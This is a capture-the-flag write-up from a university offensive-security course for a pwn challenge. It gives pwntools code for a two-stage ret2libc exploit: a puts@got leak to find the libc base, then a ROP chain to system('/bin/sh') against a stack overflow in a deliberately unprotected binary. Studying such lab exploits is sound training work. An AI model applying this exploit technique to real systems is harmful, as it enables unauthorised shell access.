# Postcard Writer

**Category:** pwn / ret2libc with puts@plt leak · **Course:** Offensive Security (PoliTo)

## Challenge

Same overall ret2libc pattern as Dusty Scrolls and Crystal Ball: an unbounded `read(0, buffer, 512)` into a 128-byte buffer, no canary, with the target libc provided.

## Exploitation

**Stage 1 — leak:** ROP into `puts(puts@got)` (with a `ret` for alignment) and return to `vuln` for a second overflow. The leaked address is read out of the banner text and trimmed to its 6 real bytes.

```python
offset_ret = 136
ret_align  = 0x000000000040101a          # bare `ret`, for 16-byte stack alignment

stage1 = flat(
    b"A" * offset_ret,
    p64(ret_align),
    p64(elf.sym.pop_rdi_ret),
    p64(elf.got['puts']),
    p64(elf.plt['puts']),
    p64(elf.sym['vuln']),                 # return to vuln for a second overflow
)
# ...
leak_puts    = u64(leak[:6].ljust(8, b"\x00"))
libc.address = leak_puts - libc.sym['puts']
```

**Stage 2 — pwn:** derive the libc base from the leaked `puts` address and ROP `system("/bin/sh")`.

```python
system = libc.sym['system']
binish = next(libc.search(b"/bin/sh\x00"))

stage2 = flat(
    b"A" * offset_ret,
    p64(elf.sym.pop_rdi_ret),
    p64(binish),
    p64(system),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie -fno-builtin-printf`: no canary, fixed binary addresses)
- `ret2libc_home` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
